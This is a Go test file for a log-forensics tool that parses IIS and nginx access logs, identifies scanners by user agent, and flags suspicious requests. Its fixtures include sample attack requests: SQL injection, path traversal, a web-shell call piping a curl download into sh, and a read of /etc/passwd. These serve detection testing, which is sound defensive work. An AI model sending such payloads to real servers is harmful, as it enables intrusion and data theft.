package trace

import (
	"maps"
	"slices"
	"strings"
	"testing"

	"github.com/get-sybers/slopmop/internal/activity"
	"github.com/get-sybers/slopmop/internal/evidence"
	"github.com/get-sybers/slopmop/internal/tooling"
)

// iisLog is a W3C log of IIS: its directives name fields, and the server's
// own address stands on every line.
const iisLog = "#Software: Microsoft Internet Information Services 10.0\r\n" +
	"#Version: 1.0\r\n" +
	"#Date: 2026-12-09 09:01:15\r\n" +
	"#Fields: date time s-ip cs-method cs-uri-stem cs-uri-query s-port cs-username c-ip cs(User-Agent) cs(Referer) sc-status sc-substatus sc-win32-status time-taken\r\n" +
	"2026-12-09 09:01:15 192.0.2.10 GET /Reports/browse - 443 - 203.0.113.77 Example+Client/1.0 - 404 0 2 15\r\n" +
	"2026-12-09 09:01:16 192.0.2.10 POST /Reports/Pages/Report.aspx id=7 443 admin 203.0.113.77 Example+Client/1.0 - 500 0 0 1247\r\n"

// accessLog is a combined log of nginx.
const accessLog = `198.51.100.20 - - [08/Sep/2026:03:12:44 +0000] "GET / HTTP/1.1" 200 5120 "-" "Example Browser/2.0"
198.51.100.20 - - [08/Sep/2026:03:12:45 +0000] "GET /about HTTP/1.1" 200 900 "https://www.example.org/" "Example Browser/2.0"
203.0.113.77 - - [08/Sep/2026:03:12:46 +0000] "GET /search?q=report HTTP/1.1" 200 300 "-" "Example Client/1.0"
`

func buildLogs(t *testing.T, files []evidence.File, texts map[string]string) map[string]Step {
	t.Helper()
	tables := loadTables(t)
	var err error
	if tables.Tooling, err = tooling.Load(); err != nil {
		t.Fatal(err)
	}
	steps := map[string]Step{}
	for _, s := range Build(files, texts, tables).Steps {
		steps[s.File.Path] = s
	}
	return steps
}

func activityNames(s Step) []string {
	var names []string
	for _, h := range s.Activities {
		names = append(names, h.Name)
	}
	return names
}

// A log is read by its requests: its directives are no fields of a record,
// and requests that show nothing are those of visitors, read for no
// indicator. A script that holds the same lines is read as a script.
func TestBuildReadsALogByItsRequests(t *testing.T) {
	files := []evidence.File{
		{Path: "inetpub/logs/LogFiles/W3SVC1/u_ex261209.log", Role: evidence.Output},
		{Path: "var/log/nginx/access.log", Role: evidence.Output},
		{Path: "var/log/nginx/access.log.1", Role: evidence.Other},
		{Path: "replay.sh", Role: evidence.Script},
	}
	texts := map[string]string{
		files[0].Path: iisLog,
		files[1].Path: accessLog,
		files[2].Path: accessLog,
		files[3].Path: accessLog,
	}
	steps := buildLogs(t, files, texts)
	for _, tt := range []struct {
		path, format string
		indicators   bool
	}{
		{files[0].Path, "w3c", false},
		{files[1].Path, "combined", false},
		{files[2].Path, "combined", false},
		{files[3].Path, "", true},
	} {
		t.Run(tt.path, func(t *testing.T) {
			s := steps[tt.path]
			if s.Log != tt.format {
				t.Errorf("Log = %q, want %q", s.Log, tt.format)
			}
			if tt.format != "" && len(s.Activities) != 0 {
				t.Errorf("activities = %q, want none", activityNames(s))
			}
			if (len(s.Matches) > 0) != tt.indicators {
				t.Errorf("indicators = %+v, want some %v", s.Matches, tt.indicators)
			}
		})
	}
}

// A request with the default user agent of a known tool names the tool with
// its lines, and its command and tactics join those of the log, whatever the
// role of the file. A plain client names no tool.
func TestBuildNamesAToolByItsUserAgent(t *testing.T) {
	const scan = `203.0.113.77 - - [08/Sep/2026:03:12:44 +0000] "GET /admin HTTP/1.1" 404 153 "-" "Fuzz Faster U Fool v2.1.0-dev"
203.0.113.77 - - [08/Sep/2026:03:13:02 +0000] "GET / HTTP/1.1" 200 5120 "-" "Mozilla/5.0 (compatible; Nmap Scripting Engine; https://nmap.org/book/nse.html)"
198.51.100.20 - - [08/Sep/2026:03:14:00 +0000] "GET /index.html HTTP/1.1" 200 900 "-" "curl/8.24.0"
203.0.113.77 - - [08/Sep/2026:03:15:00 +0000] "GET /backup HTTP/1.1" 404 153 "-" "Fuzz Faster U Fool v2.1.0-dev"
198.51.100.9 - - [08/Sep/2026:03:16:00 +0000] "GET /docs HTTP/1.1" 200 900 "-" "Claude-User (claude-code/2.1.98; +https://support.anthropic.com/)"
`
	files := []evidence.File{
		{Path: "var/log/nginx/access.log", Role: evidence.Output},
		{Path: "var/log/nginx/access.log.1", Role: evidence.Other},
		{Path: "notes.txt", Role: evidence.Output},
	}
	texts := map[string]string{
		files[0].Path: scan,
		files[1].Path: scan,
		files[2].Path: "The scan ran as Fuzz Faster U Fool v2.1.0-dev.\n",
	}
	steps := buildLogs(t, files, texts)
	for _, tt := range []struct {
		path    string
		known   []string
		sent    []Sent
		tools   []string
		tactics []string
	}{
		{files[0].Path, []string{"Claude Code", "ffuf", "Nmap"}, []Sent{
			{"ffuf", 1, `2026-09-08T03:12:44Z 203.0.113.77 GET 404 /admin`},
			{"Nmap", 2, `2026-09-08T03:13:02Z 203.0.113.77 GET 200 /`},
			{"ffuf", 4, `2026-09-08T03:15:00Z 203.0.113.77 GET 404 /backup`},
			{"Claude Code", 5, `2026-09-08T03:16:00Z 198.51.100.9 GET 200 /docs`},
		}, []string{"ffuf", "nmap"}, []string{"Reconnaissance", "Discovery"}},
		{files[1].Path, []string{"Claude Code", "ffuf", "Nmap"}, nil, []string{"ffuf", "nmap"}, []string{"Reconnaissance", "Discovery"}},
		{files[2].Path, nil, nil, nil, nil},
	} {
		t.Run(tt.path, func(t *testing.T) {
			s := steps[tt.path]
			var known []string
			for _, tool := range s.Known {
				known = append(known, tool.Name)
			}
			if !slices.Equal(known, tt.known) {
				t.Errorf("Known = %q, want %q", known, tt.known)
			}
			if tt.sent != nil && !slices.Equal(s.Sent, tt.sent) {
				t.Errorf("Sent = %+v, want %+v", s.Sent, tt.sent)
			}
			if !slices.Equal(s.Tools, tt.tools) || !slices.Equal(s.Tactics, tt.tactics) {
				t.Errorf("tools %q tactics %q, want %q %q", s.Tools, s.Tactics, tt.tools, tt.tactics)
			}
			for _, c := range s.Commands {
				if c.Tool == "ffuf" && c.Line != 1 {
					t.Errorf("the command of ffuf stands on line %d, want 1", c.Line)
				}
			}
		})
	}
}

// A request shows an activity by its shape once it is decoded, in a W3C log
// as in a combined one, on the line it has in the file.
func TestBuildFindsActivitiesInRequests(t *testing.T) {
	files := []evidence.File{
		{Path: "inetpub/logs/LogFiles/W3SVC1/u_ex260908.log", Role: evidence.Output},
		{Path: "var/log/nginx/access.log", Role: evidence.Output},
	}
	texts := map[string]string{
		files[0].Path: "#Version: 1.0\r\n" +
			"#Fields: date time s-ip cs-method cs-uri-stem cs-uri-query c-ip cs(User-Agent) sc-status\r\n" +
			"2026-09-08 03:21:10 192.0.2.10 PUT /datastore/image image=..%2F..%2Fopt%2Fapp%2Fsitecustomize 203.0.113.77 python-requests/2.34.2 200\r\n" +
			"2026-09-08 03:21:11 192.0.2.10 GET /files/report..pdf - 198.51.100.20 Example+Browser/2.0 200\r\n",
		files[1].Path: `198.51.100.20 - - [08/Sep/2026:03:41:00 +0000] "GET /search?q=select HTTP/1.1" 200 900 "-" "Example Browser/2.0"
203.0.113.77 - - [08/Sep/2026:03:41:01 +0000] "GET /search?q=1%27%20UNION%20ALL%20SELECT%20NULL--%20- HTTP/1.1" 500 0 "-" "sqlmap/1.10.12#stable (https://sqlmap.org)"
`,
	}
	steps := buildLogs(t, files, texts)
	for _, tt := range []struct {
		path, activity string
		line           int
		tactic         string
	}{
		{files[0].Path, "PathTraversalRequest", 3, "InitialAccess"},
		{files[1].Path, "SqlInjectionRequest", 2, "InitialAccess"},
	} {
		s := steps[tt.path]
		if len(s.Activities) != 1 || s.Activities[0].Name != tt.activity || s.Activities[0].Lines != 1 {
			t.Errorf("%s: activities %+v, want %s on one line", tt.path, s.Activities, tt.activity)
			continue
		}
		if e := s.Activities[0].Evidence[0]; e.Line != tt.line || !slices.Equal(e.By, []activity.Subject{{Label: "asked by", Value: "203.0.113.77"}}) {
			t.Errorf("%s: evidence %+v, want line %d asked by the client", tt.path, e, tt.line)
		}
		if !slices.Contains(s.Tactics, tt.tactic) {
			t.Errorf("%s: tactics %q lack %s", tt.path, s.Tactics, tt.tactic)
		}
	}
}

// Only the requests of a client that shows something are read for
// indicators: all of them, each on its line, with the user agent whole and
// read for nothing else. The server's own address is none.
func TestBuildReadsIndicatorsOfClientsThatShowSomething(t *testing.T) {
	const log = `198.51.100.20 - - [08/Sep/2026:03:12:40 +0000] "GET /?ref=www.example.org HTTP/1.1" 200 5120 "-" "Example Browser/2.0"
203.0.113.77 - - [08/Sep/2026:03:12:41 +0000] "GET /fetch?url=http://203.0.113.9/a.txt HTTP/1.1" 200 12 "-" "Example Client/1.0"
203.0.113.77 - - [08/Sep/2026:03:12:44 +0000] "GET /search?q=1%27%20UNION%20ALL%20SELECT%20NULL--%20- HTTP/1.1" 500 0 "-" "sqlmap/1.10.12#stable (https://sqlmap.org)"
198.51.100.9 - - [08/Sep/2026:03:16:00 +0000] "GET /docs HTTP/1.1" 200 900 "-" "Claude-User (claude-code/2.1.98; +https://support.anthropic.com/)"
- - - [08/Sep/2026:03:17:00 +0000] "GET /x/../../etc/hosts HTTP/1.1" 400 0 "-" "-"
- - - [08/Sep/2026:03:17:01 +0000] "GET /?host=www.example.net HTTP/1.1" 200 0 "-" "-"
`
	files := []evidence.File{
		{Path: "var/log/nginx/access.log", Role: evidence.Output},
		{Path: "inetpub/logs/LogFiles/W3SVC1/u_ex261209.log", Role: evidence.Output},
	}
	texts := map[string]string{
		files[0].Path: log,
		files[1].Path: "#Fields: date time s-ip cs-method cs-uri-stem cs-uri-query c-ip cs(User-Agent) sc-status\n" +
			"2026-12-09 09:01:15 192.0.2.10 GET /Reports/browse - 203.0.113.77 Fuzz+Faster+U+Fool+v2.1.0-dev 404\n",
	}
	steps := buildLogs(t, files, texts)
	for _, tt := range []struct {
		path string
		want map[string]int
	}{
		{files[0].Path, map[string]int{
			"203.0.113.77": 2, "http://203.0.113.9/a.txt": 2, "203.0.113.9": 2, "Example Client/1.0": 2,
			"sqlmap/1.10.12#stable (https://sqlmap.org)": 3,
			"198.51.100.9": 4, "Claude-User (claude-code/2.1.98; +https://support.anthropic.com/)": 4,
		}},
		{files[1].Path, map[string]int{"203.0.113.77": 2, "Fuzz Faster U Fool v2.1.0-dev": 2}},
	} {
		t.Run(tt.path, func(t *testing.T) {
			got := map[string]int{}
			for _, m := range steps[tt.path].Matches {
				got[m.Value] = m.Line
				// Each user agent here holds a space, and no other indicator does.
				if (m.Type == "UserAgent") != strings.Contains(m.Value, " ") {
					t.Errorf("%s is read as %s", m.Value, m.Type)
				}
			}
			if !maps.Equal(got, tt.want) {
				t.Errorf("indicators = %v, want %v", got, tt.want)
			}
		})
	}
}

// A command a request carries in a parameter is read as a script's command
// is: a download piped to a shell, and a read of the file of accounts, each
// on the line of its request.
func TestBuildReadsACommandInARequest(t *testing.T) {
	const log = `198.51.100.20 - - [08/Sep/2026:03:50:00 +0000] "GET / HTTP/1.1" 200 5120 "-" "Example Browser/2.0"
203.0.113.77 - - [08/Sep/2026:03:50:01 +0000] "GET /uploads/c.php?c=curl+-s+http://203.0.113.5/x.sh+|+sh HTTP/1.1" 200 12 "-" "curl/8.24.0"
203.0.113.77 - - [08/Sep/2026:03:50:02 +0000] "GET /uploads/c.php?c=cat%20/etc/passwd HTTP/1.1" 200 900 "-" "curl/8.24.0"
`
	files := []evidence.File{{Path: "var/log/nginx/access.log", Role: evidence.Output}}
	steps := buildLogs(t, files, map[string]string{files[0].Path: log})
	lines := map[string][]int{}
	for _, h := range steps[files[0].Path].Activities {
		for _, e := range h.Evidence {
			lines[h.Name] = append(lines[h.Name], e.Line)
		}
	}
	for _, tt := range []struct {
		activity string
		line     int
		text     string
	}{
		{"ShellDownloadAndExecute", 2, "2026-09-08T03:50:01Z 203.0.113.77 GET 200 /uploads/c.php?c=curl -s http://203.0.113.5/x.sh | sh"},
		{"LocalAccountEnumeration", 3, "2026-09-08T03:50:02Z 203.0.113.77 GET 200 /uploads/c.php?c=cat /etc/passwd"},
	} {
		if !slices.Equal(lines[tt.activity], []int{tt.line}) {
			t.Errorf("%s stands on lines %v, want %d: %v", tt.activity, lines[tt.activity], tt.line, lines)
		}
		for _, h := range steps[files[0].Path].Activities {
			if h.Name == tt.activity && h.Evidence[0].Text != tt.text {
				t.Errorf("%s quotes %q, want %q", tt.activity, h.Evidence[0].Text, tt.text)
			}
		}
	}
}
